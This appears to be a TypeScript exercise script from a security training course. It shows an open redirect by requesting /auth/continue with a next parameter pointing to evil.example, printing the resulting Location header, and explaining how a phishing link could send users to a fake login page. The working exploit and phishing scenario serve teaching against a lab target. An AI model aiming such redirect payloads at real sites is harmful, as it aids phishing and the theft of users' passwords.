// Day 6 · Break it: ?next= sends users to another website after login.
// Usage: npm run attack:day06-open-redirect
import { start } from "./lib";
import { request } from "../checks/lib/http";
import { BASE_URL } from "../checks/lib/target";

async function main() {
  start("Day 6 · Open redirect through ?next=");
  const reply = await request(`/auth/continue?next=${encodeURIComponent("https://evil.example/login")}`, { redirect: "manual" });
  console.log(`GET /auth/continue?next=https://evil.example/login → ${reply.status}, Location: ${reply.headers.get("location")}`);
  console.log(`\nA phishing email could link to ${BASE_URL}/login?next=https://evil.example/login`);
  console.log("The link really is your site, the user logs in, and lands on a fake copy asking for the password again.");
  process.exit(0);
}

main();
